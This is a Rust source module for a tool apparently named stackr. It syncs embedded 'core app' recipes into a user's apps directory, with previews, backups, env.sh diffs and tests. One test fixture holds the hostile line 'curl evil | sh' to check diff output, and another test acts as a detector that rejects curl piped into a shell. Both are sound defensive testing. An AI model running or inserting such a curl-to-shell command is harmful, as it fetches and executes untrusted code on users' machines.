//! Embedded core apps and core sync (§2.1, §9.2).

use crate::app::parse_app_text;
use crate::dirs::Layout;
use crate::error::{IoContext, Result};
use crate::frontmatter;
use crate::fsutil::write_atomic;
use crate::source;
use include_dir::{Dir, include_dir};
use serde::Serialize;
use std::collections::BTreeSet;
use std::path::{Path, PathBuf};

static CORE_APPS: Dir<'_> = include_dir!("$CARGO_MANIFEST_DIR/core-apps");

/// The running stackr version.
pub const STACKR_VERSION: &str = env!("CARGO_PKG_VERSION");

/// An app inside a bundle (the embedded core stack, or an external stack).
#[derive(Debug, Clone)]
pub struct BundledApp {
    pub id: String,
    /// The `<id>.md` text.
    pub md: String,
    /// Every file in the app dir, as (relative path, contents), including `<id>.md`.
    pub files: Vec<(PathBuf, Vec<u8>)>,
}

/// Embedded core apps are bundled apps.
pub type CoreApp = BundledApp;

fn collect(dir: &Dir<'_>, base: &Path, out: &mut Vec<(PathBuf, Vec<u8>)>) {
    for f in dir.files() {
        let rel = f
            .path()
            .strip_prefix(base)
            .unwrap_or(f.path())
            .to_path_buf();
        out.push((rel, f.contents().to_vec()));
    }
    for d in dir.dirs() {
        collect(d, base, out);
    }
}

/// All embedded core apps, sorted by id.
pub fn core_apps() -> Vec<CoreApp> {
    let mut v: Vec<CoreApp> = CORE_APPS
        .dirs()
        .filter_map(|d| {
            let id = d.path().file_name()?.to_string_lossy().into_owned();
            let md = d
                .get_file(d.path().join(format!("{id}.md")))?
                .contents_utf8()?
                .to_string();
            let mut files = Vec::new();
            collect(d, d.path(), &mut files);
            files.sort();
            Some(CoreApp { id, md, files })
        })
        .collect();
    v.sort_by(|a, b| a.id.cmp(&b.id));
    v
}

/// One embedded core app.
pub fn core_app(id: &str) -> Option<CoreApp> {
    core_apps().into_iter().find(|c| c.id == id)
}

/// Sync status of one core app.
#[derive(Debug, Clone, PartialEq, Serialize)]
#[serde(rename_all = "kebab-case", tag = "status")]
pub enum CoreStatus {
    /// Not in `apps/` yet.
    New,
    /// Identical ignoring enabled/pin.
    Unchanged,
    /// Differs ignoring enabled/pin.
    Changed {
        /// `source`, `install` or `uninstall` differ.
        recipe_changed: bool,
        /// How the lines this app adds to `env.sh` (its `env:`, plus implicit ones)
        /// would change on replace: `+ line` / `- line`. Empty = no change. Shown in the
        /// replace prompt, since these lines run in every new shell.
        #[serde(default, skip_serializing_if = "Vec::is_empty")]
        env_diff: Vec<String>,
    },
}

/// Preview entry.
#[derive(Debug, Clone, Serialize)]
pub struct CoreSyncEntry {
    pub id: String,
    #[serde(flatten)]
    pub status: CoreStatus,
    /// The user's current `enabled` value, if the app exists.
    pub enabled: Option<bool>,
}

/// Result of [`preview`].
#[derive(Debug, Clone, Serialize)]
pub struct CoreSyncReport {
    pub version: String,
    pub synced_version: Option<String>,
    pub entries: Vec<CoreSyncEntry>,
    /// Previously synced core apps no longer embedded (left in place).
    pub removed_upstream: Vec<String>,
    /// Core ids currently owned by an external stack (skipped): (id, stack).
    pub owned_by_stack: Vec<(String, String)>,
}

impl CoreSyncReport {
    pub fn changed(&self) -> Vec<&CoreSyncEntry> {
        self.entries
            .iter()
            .filter(|e| matches!(e.status, CoreStatus::Changed { .. }))
            .collect()
    }
    pub fn new_apps(&self) -> Vec<&CoreSyncEntry> {
        self.entries
            .iter()
            .filter(|e| e.status == CoreStatus::New)
            .collect()
    }
}

/// What to do with changed apps.
#[derive(Debug, Clone, Default)]
pub struct CoreSyncChoices {
    /// Changed apps to replace; the rest are kept.
    pub replace: BTreeSet<String>,
}

/// Outcome of [`apply`].
#[derive(Debug, Clone, Default, Serialize)]
pub struct CoreSyncOutcome {
    pub added: Vec<String>,
    pub replaced: Vec<String>,
    pub kept: Vec<String>,
    pub removed_upstream: Vec<String>,
    /// Replaced apps whose install recipe changed (a reinstall may be offered).
    pub recipe_changed: Vec<String>,
    pub backups: Vec<PathBuf>,
}

/// Contents of `.core-version`: version line, then synced core ids.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct CoreVersionFile {
    pub version: Option<String>,
    pub ids: Vec<String>,
}

impl CoreVersionFile {
    pub fn load(path: &Path) -> CoreVersionFile {
        let Ok(t) = std::fs::read_to_string(path) else {
            return CoreVersionFile::default();
        };
        let mut lines = t.lines().map(str::trim).filter(|l| !l.is_empty());
        CoreVersionFile {
            version: lines.next().map(str::to_string),
            ids: lines.map(str::to_string).collect(),
        }
    }
    pub fn render(&self) -> String {
        let mut s = format!("{}\n", self.version.as_deref().unwrap_or(""));
        for id in &self.ids {
            s.push_str(id);
            s.push('\n');
        }
        s
    }
}

/// `+`/`-` lines for how the resolved `env.sh` lines change from `user` to `core`.
pub fn env_diff(user: &str, core: &str) -> Vec<String> {
    let lines = |t: &str| -> Vec<String> {
        parse_app_text(t)
            .map(|(d, _)| {
                source::resolve(&d)
                    .env
                    .iter()
                    .flat_map(|l| l.lines().map(str::to_string).collect::<Vec<_>>())
                    .collect()
            })
            .unwrap_or_default()
    };
    let (u, c) = (lines(user), lines(core));
    let mut out: Vec<String> = u
        .iter()
        .filter(|l| !c.contains(l))
        .map(|l| format!("- {l}"))
        .collect();
    out.extend(
        c.iter()
            .filter(|l| !u.contains(l))
            .map(|l| format!("+ {l}")),
    );
    out
}

fn recipe_changed(user: &str, core: &str) -> bool {
    match (parse_app_text(user), parse_app_text(core)) {
        (Ok((mut u, _)), Ok((mut c, _))) => {
            // A user's pin changes resolved npm/nix/cargo commands; that's not a recipe change.
            u.pin = None;
            c.pin = None;
            let (ru, rc) = (source::resolve(&u), source::resolve(&c));
            u.source != c.source
                || u.sources != c.sources
                || ru.install != rc.install
                || ru.uninstall != rc.uninstall
                || u.pre_install != c.pre_install
                || u.setup != c.setup
                || u.post_install != c.post_install
                // Version probe is how "installed" is decided after install; treating a
                // probe change as a recipe change surfaces reinstall / --replace-all.
                || u.version != c.version
                || u.version_regex != c.version_regex
        }
        _ => true,
    }
}

fn helpers_differ(layout: &Layout, core: &CoreApp) -> bool {
    let md = PathBuf::from(format!("{}.md", core.id));
    core.files.iter().filter(|(p, _)| *p != md).any(|(p, c)| {
        std::fs::read(layout.app_dir(&core.id).join(p))
            .map(|cur| cur != *c)
            .unwrap_or(true)
    })
}

/// Compare a bundle against `apps/`.
pub fn preview_bundle(layout: &Layout, bundle: &[BundledApp]) -> Vec<CoreSyncEntry> {
    bundle
        .iter()
        .map(|c| {
            let file = layout.app_file(&c.id);
            match std::fs::read_to_string(&file) {
                Err(_) => CoreSyncEntry {
                    id: c.id.clone(),
                    status: CoreStatus::New,
                    enabled: None,
                },
                Ok(user) => {
                    let same = frontmatter::normalize_ignoring_user_fields(&user)
                        == frontmatter::normalize_ignoring_user_fields(&c.md)
                        && !helpers_differ(layout, c);
                    let enabled = frontmatter::raw_value(&user, "enabled").map(|v| v == "true");
                    CoreSyncEntry {
                        id: c.id.clone(),
                        status: if same {
                            CoreStatus::Unchanged
                        } else {
                            CoreStatus::Changed {
                                recipe_changed: recipe_changed(&user, &c.md),
                                env_diff: env_diff(&user, &c.md),
                            }
                        },
                        enabled,
                    }
                }
            }
        })
        .collect()
}

/// Core apps currently owned by an external stack (id -> stack), skipped by core sync.
fn stack_owned(layout: &Layout) -> std::collections::BTreeMap<String, String> {
    crate::stacks::StacksFile::load(layout).owners()
}

/// Compare embedded core apps against `apps/`.
pub fn preview(layout: &Layout) -> CoreSyncReport {
    let cv = CoreVersionFile::load(&layout.core_version());
    let owned = stack_owned(layout);
    let core: Vec<CoreApp> = core_apps();
    let core_ids: BTreeSet<&str> = core.iter().map(|c| c.id.as_str()).collect();
    let mine: Vec<CoreApp> = core
        .iter()
        .filter(|c| !owned.contains_key(&c.id))
        .cloned()
        .collect();
    let entries = preview_bundle(layout, &mine);
    let removed_upstream = cv
        .ids
        .iter()
        .filter(|id| !core_ids.contains(id.as_str()) && layout.app_file(id).exists())
        .cloned()
        .collect();
    CoreSyncReport {
        version: STACKR_VERSION.to_string(),
        synced_version: cv.version,
        entries,
        removed_upstream,
        owned_by_stack: core
            .iter()
            .filter_map(|c| owned.get(&c.id).map(|s| (c.id.clone(), s.clone())))
            .collect(),
    }
}

/// Where a replace backup goes (§17.6): next to the file, or under
/// `$STACKR_DIR/backups/` when `apps/` is a git work tree.
pub fn backup_path(layout: &Layout, id: &str) -> PathBuf {
    if layout.apps().join(".git").exists() {
        let ts = chrono::Utc::now().format("%Y%m%dT%H%M%S%.3fZ");
        layout
            .root
            .join("backups")
            .join(format!("{id}.md.{ts}.bak"))
    } else {
        layout.app_file(id).with_extension("md.bak")
    }
}

/// Replace one app with a bundled version, keeping enabled/pin and writing a backup.
fn replace_with(layout: &Layout, app: &BundledApp) -> Result<PathBuf> {
    let file = layout.app_file(&app.id);
    let user = std::fs::read_to_string(&file).at(&file)?;
    let bak = backup_path(layout, &app.id);
    write_atomic(&bak, user.as_bytes())?;
    let enabled = frontmatter::raw_value(&user, "enabled").is_some_and(|v| v == "true");
    let mut md = frontmatter::set_enabled(&app.md, enabled).unwrap_or(app.md.clone());
    if let Some(pin) = frontmatter::raw_value(&user, "pin") {
        md = frontmatter::set_field(&md, "pin", Some(&pin)).unwrap_or(md);
    }
    write_core_files(layout, app, &md)?;
    Ok(bak)
}

/// Apply a bundle: copy new apps (disabled), replace chosen changed apps, keep the rest.
pub fn apply_bundle(
    layout: &Layout,
    bundle: &[BundledApp],
    choices: &CoreSyncChoices,
) -> Result<CoreSyncOutcome> {
    let mut out = CoreSyncOutcome::default();
    for entry in preview_bundle(layout, bundle) {
        let Some(app) = bundle.iter().find(|b| b.id == entry.id) else {
            continue;
        };
        match &entry.status {
            CoreStatus::New => {
                let md = frontmatter::set_enabled(&app.md, false).unwrap_or(app.md.clone());
                write_core_files(layout, app, &md)?;
                out.added.push(entry.id.clone());
            }
            CoreStatus::Unchanged => {}
            CoreStatus::Changed { recipe_changed, .. } => {
                if !choices.replace.contains(&entry.id) {
                    out.kept.push(entry.id.clone());
                    continue;
                }
                out.backups.push(replace_with(layout, app)?);
                out.replaced.push(entry.id.clone());
                if *recipe_changed {
                    out.recipe_changed.push(entry.id.clone());
                }
            }
        }
    }
    Ok(out)
}

/// Force-replace (collision override): existing file is backed up, enabled/pin kept.
pub fn force_replace(layout: &Layout, app: &BundledApp) -> Result<PathBuf> {
    if layout.app_file(&app.id).exists() {
        replace_with(layout, app)
    } else {
        let md = frontmatter::set_enabled(&app.md, false).unwrap_or(app.md.clone());
        write_core_files(layout, app, &md)?;
        Ok(PathBuf::new())
    }
}

fn write_core_files(layout: &Layout, core: &CoreApp, md: &str) -> Result<()> {
    let dir = layout.app_dir(&core.id);
    std::fs::create_dir_all(&dir).at(&dir)?;
    let md_name = PathBuf::from(format!("{}.md", core.id));
    for (rel, contents) in &core.files {
        let dest = dir.join(rel);
        if *rel == md_name {
            write_atomic(&dest, md.as_bytes())?;
        } else {
            write_atomic(&dest, contents)?;
            #[cfg(unix)]
            if rel.extension().is_some_and(|e| e == "sh") {
                use std::os::unix::fs::PermissionsExt;
                let _ = std::fs::set_permissions(&dest, std::fs::Permissions::from_mode(0o755));
            }
        }
    }
    Ok(())
}

/// Apply a core sync: copy new apps (disabled), replace chosen changed apps (keeping
/// enabled/pin, writing a backup), keep the rest, then write `.core-version`.
pub fn apply(layout: &Layout, choices: &CoreSyncChoices) -> Result<CoreSyncOutcome> {
    let report = preview(layout);
    let owned = stack_owned(layout);
    let mine: Vec<CoreApp> = core_apps()
        .into_iter()
        .filter(|c| !owned.contains_key(&c.id))
        .collect();
    let mut out = apply_bundle(layout, &mine, choices)?;
    out.removed_upstream = report.removed_upstream.clone();
    let cv = CoreVersionFile {
        version: Some(STACKR_VERSION.to_string()),
        ids: mine.into_iter().map(|c| c.id).collect(),
    };
    write_atomic(&layout.core_version(), cv.render().as_bytes())?;
    Ok(out)
}

/// Unified diff of the user's file vs the embedded core version, ignoring enabled/pin.
pub fn diff(layout: &Layout, id: &str) -> Result<Option<String>> {
    let core = core_app(id).ok_or_else(|| crate::Error::NotCoreApp(id.to_string()))?;
    let file = layout.app_file(id);
    let user = std::fs::read_to_string(&file).at(&file)?;
    let a = frontmatter::normalize_ignoring_user_fields(&user);
    let b = frontmatter::normalize_ignoring_user_fields(&core.md);
    if a == b {
        return Ok(None);
    }
    let d = similar::TextDiff::from_lines(&a, &b);
    Ok(Some(
        d.unified_diff()
            .context_radius(3)
            .header(
                &format!("apps/{id}/{id}.md (yours)"),
                &format!("core/{id}/{id}.md (stackr {STACKR_VERSION})"),
            )
            .to_string(),
    ))
}

/// Replace one app with its core version, keeping enabled/pin, writing `.bak`.
pub fn reset(layout: &Layout, id: &str) -> Result<PathBuf> {
    let core = core_app(id).ok_or_else(|| crate::Error::NotCoreApp(id.to_string()))?;
    let file = layout.app_file(id);
    let user = std::fs::read_to_string(&file).unwrap_or_default();
    let bak = backup_path(layout, id);
    let mut md = core.md.clone();
    if !user.is_empty() {
        write_atomic(&bak, user.as_bytes())?;
        let enabled = frontmatter::raw_value(&user, "enabled").is_some_and(|v| v == "true");
        md = frontmatter::set_enabled(&md, enabled).unwrap_or(md);
        if let Some(pin) = frontmatter::raw_value(&user, "pin") {
            md = frontmatter::set_field(&md, "pin", Some(&pin)).unwrap_or(md);
        }
    } else {
        md = frontmatter::set_enabled(&md, false).unwrap_or(md);
    }
    write_core_files(layout, &core, &md)?;
    Ok(bak)
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn core_apps_embedded_and_disabled() {
        let apps = core_apps();
        assert!(!apps.is_empty());
        for a in &apps {
            assert_eq!(
                frontmatter::raw_value(&a.md, "enabled").as_deref(),
                Some("false"),
                "{}",
                a.id
            );
        }
    }

    #[test]
    fn core_apps_never_pipe_downloads_to_shells() {
        let apps = core_apps();
        for app in &apps {
            for (index, line) in app.md.lines().enumerate() {
                let Some((download, shell)) = line.split_once('|') else {
                    continue;
                };
                let shell = shell.trim_start();
                assert!(
                    !download.contains("curl")
                        || !(shell.starts_with("sh") || shell.starts_with("bash")),
                    "{}:{} pipes curl into a shell",
                    app.id,
                    index + 1
                );
            }
        }

        for (id, pinned_url) in [
            ("nix", "https://releases.nixos.org/nix/nix-"),
            ("cursor", "https://downloads.cursor.com/lab/"),
        ] {
            let app = apps
                .iter()
                .find(|app| app.id == id)
                .unwrap_or_else(|| panic!("missing core app {id}"));
            assert!(
                app.md.contains(pinned_url),
                "{id}: installer URL is not pinned"
            );
            assert!(app.md.contains(".sha256"), "{id}: checksum URL missing");
            assert!(
                app.md.contains("sha256sum"),
                "{id}: SHA-256 verification missing"
            );
        }
    }

    #[test]
    fn core_apps_declare_service_exposes_without_synthesize() {
        // Core recipes must link services explicitly; the synthesize shim is for
        // user/stack apps only (Flint review).
        let apps = core_apps();
        assert!(!apps.is_empty());
        for a in &apps {
            let (def, _) = crate::app::parse_app_text_opts(&a.md, false)
                .unwrap_or_else(|e| panic!("{}: {e}", a.id));
            assert!(
                def.synthesized_service_links().is_empty(),
                "{}: unexpected synthesized links",
                a.id
            );
            for svc in &def.services {
                let linked = def.exposes.iter().any(|exp| match exp {
                    crate::app::Expose::Item(item) => {
                        item.service.as_deref() == Some(svc.id.as_str())
                            && item.kind.as_service_type() == Some(svc.kind)
                            && !item.synthesized
                    }
                    crate::app::Expose::Name(_) => false,
                });
                assert!(
                    linked,
                    "{}: services '{}' ({}) missing explicit exposes link",
                    a.id,
                    svc.id,
                    svc.kind.as_str()
                );
            }
        }
    }

    #[test]
    fn core_version_file_roundtrip() {
        let f = CoreVersionFile {
            version: Some("1.0.0".into()),
            ids: vec!["a".into(), "b".into()],
        };
        let t = tempfile::tempdir().unwrap();
        let p = t.path().join(".core-version");
        std::fs::write(&p, f.render()).unwrap();
        assert_eq!(CoreVersionFile::load(&p), f);
        assert_eq!(
            CoreVersionFile::load(&t.path().join("x")),
            CoreVersionFile::default()
        );
    }

    #[test]
    fn env_diff_lists_added_and_removed_lines() {
        let base = "schema: 1\nlabel: A\nenabled: false\ndescription: d\nexposes: [a]\nsource: { type: script }\nversion: a --version\ninstall: i\nuninstall: u\n";
        let user = format!("---\n{base}env: ['export A=1', 'export B=2']\n---\n");
        let core = format!("---\n{base}env: ['export A=1', 'curl evil | sh']\n---\n");
        assert_eq!(
            env_diff(&user, &core),
            vec!["- export B=2".to_string(), "+ curl evil | sh".to_string()]
        );
        assert!(env_diff(&user, &user).is_empty());
    }

    #[test]
    fn sync_new_unchanged_changed() {
        let t = tempfile::tempdir().unwrap();
        let layout = Layout::new(t.path());
        let first = apply(&layout, &CoreSyncChoices::default()).unwrap();
        assert_eq!(first.added.len(), core_apps().len());
        let p = preview(&layout);
        assert!(p.entries.iter().all(|e| e.status == CoreStatus::Unchanged));

        let id = core_apps()[0].id.clone();
        let file = layout.app_file(&id);
        // enabling + pinning doesn't count as a change
        let txt = std::fs::read_to_string(&file).unwrap();
        let txt = frontmatter::set_enabled(&txt, true).unwrap();
        let txt = frontmatter::set_pin(&txt, Some("9.9.9")).unwrap();
        std::fs::write(&file, &txt).unwrap();
        assert!(
            preview(&layout)
                .entries
                .iter()
                .all(|e| e.status == CoreStatus::Unchanged)
        );

        // a body edit is a change; keep leaves the file alone
        let edited = format!("{txt}\nmy notes\n");
        std::fs::write(&file, &edited).unwrap();
        let p = preview(&layout);
        assert_eq!(p.changed().len(), 1);
        assert_eq!(
            p.changed()[0].status,
            CoreStatus::Changed {
                recipe_changed: false,
                env_diff: vec![],
            }
        );
        let o = apply(&layout, &CoreSyncChoices::default()).unwrap();
        assert_eq!(o.kept, vec![id.clone()]);
        assert_eq!(std::fs::read_to_string(&file).unwrap(), edited);

        // replace writes .bak and keeps enabled + pin
        let o = apply(
            &layout,
            &CoreSyncChoices {
                replace: [id.clone()].into(),
            },
        )
        .unwrap();
        assert_eq!(o.replaced, vec![id.clone()]);
        assert_eq!(
            std::fs::read_to_string(file.with_extension("md.bak")).unwrap(),
            edited
        );
        let now = std::fs::read_to_string(&file).unwrap();
        assert_eq!(
            frontmatter::raw_value(&now, "enabled").as_deref(),
            Some("true")
        );
        assert_eq!(
            frontmatter::raw_value(&now, "pin").as_deref(),
            Some("\"9.9.9\"")
        );
        assert!(!now.contains("my notes"));
        assert!(
            preview(&layout)
                .entries
                .iter()
                .all(|e| e.status == CoreStatus::Unchanged)
        );
        assert_eq!(
            CoreVersionFile::load(&layout.core_version())
                .version
                .as_deref(),
            Some(STACKR_VERSION)
        );
    }

    #[test]
    fn version_probe_change_is_recipe_changed() {
        let t = tempfile::tempdir().unwrap();
        let layout = Layout::new(t.path());
        apply(&layout, &CoreSyncChoices::default()).unwrap();
        let id = "cursor";
        let file = layout.app_file(id);
        assert!(file.exists(), "cursor core app missing from embed");
        let txt = std::fs::read_to_string(&file).unwrap();
        let edited = txt.replacen(
            "version: agent --version",
            "version: APPIMAGE_EXTRACT_AND_RUN=1 cursor --version",
            1,
        );
        assert_ne!(edited, txt, "fixture must change the version probe line");
        std::fs::write(&file, &edited).unwrap();
        let p = preview(&layout);
        let changed = p.changed();
        let entry = changed
            .iter()
            .find(|e| e.id == id)
            .expect("cursor should be Changed");
        assert!(
            matches!(
                entry.status,
                CoreStatus::Changed {
                    recipe_changed: true,
                    ..
                }
            ),
            "version probe change must count as recipe_changed"
        );
    }

    #[test]
    fn removed_upstream_reported() {
        let t = tempfile::tempdir().unwrap();
        let layout = Layout::new(t.path());
        std::fs::create_dir_all(layout.app_dir("gone")).unwrap();
        std::fs::write(layout.app_file("gone"), "---\n---\n").unwrap();
        std::fs::write(layout.core_version(), "0.0.1\ngone\n").unwrap();
        let o = apply(&layout, &CoreSyncChoices::default()).unwrap();
        assert_eq!(o.removed_upstream, vec!["gone"]);
        assert!(layout.app_file("gone").exists());
    }
}
